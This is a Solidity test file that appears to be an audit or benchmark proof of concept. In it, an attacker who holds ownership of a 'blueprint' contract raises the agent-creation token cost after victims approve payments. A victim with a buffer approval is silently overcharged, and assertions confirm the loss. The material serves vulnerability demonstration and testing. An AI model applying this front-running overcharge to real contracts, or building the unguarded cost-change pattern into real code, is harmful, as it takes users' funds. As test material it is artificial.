// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xB0B);
        address victim = vm.addr(0xCAFE);
        address exactVictim = vm.addr(0xDEAD);

        // Setup: add payment token and set initial cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Mint tokens and approve
        mockToken.mint(victim, 1000e18);
        mockToken.mint(exactVictim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 150e18); // buffer approval

        vm.prank(exactVictim);
        mockToken.approve(address(blueprint), 100e18); // exact approval

        // Transfer ownership to attacker so attacker can raise cost
        blueprint.transferOwnership(attacker);

        // Register for impact measurement
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_overcharge", 40e18);

        // --- Exact-approval victim: cost raised to 400e18 -> revert, no loss ---
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        bytes32 pid1 = keccak256("pid1");
        vm.prank(exactVictim);
        vm.expectRevert();
        blueprint.createAgentWithToken(pid1, "proposal", address(0), "url", address(mockToken));

        // --- Partial-buffer victim: cost raised to 140e18 (under 150e18 allowance) -> silent overcharge ---
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 140e18);

        uint256 balBefore = mockToken.balanceOf(victim);
        bytes32 pid2 = keccak256("pid2");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid2, "proposal", address(0), "url", address(mockToken));
        uint256 balAfter = mockToken.balanceOf(victim);

        uint256 paid = balBefore - balAfter;
        // Victim agreed to 100e18 but was charged 140e18 (bounded only by allowance)
        assertEq(paid, 140e18, "victim overcharged");
        assertGt(paid, 100e18, "no overcharge beyond agreed cost");
        assertEq(paid - 100e18, 40e18, "excess overcharge mismatch");
    }
}

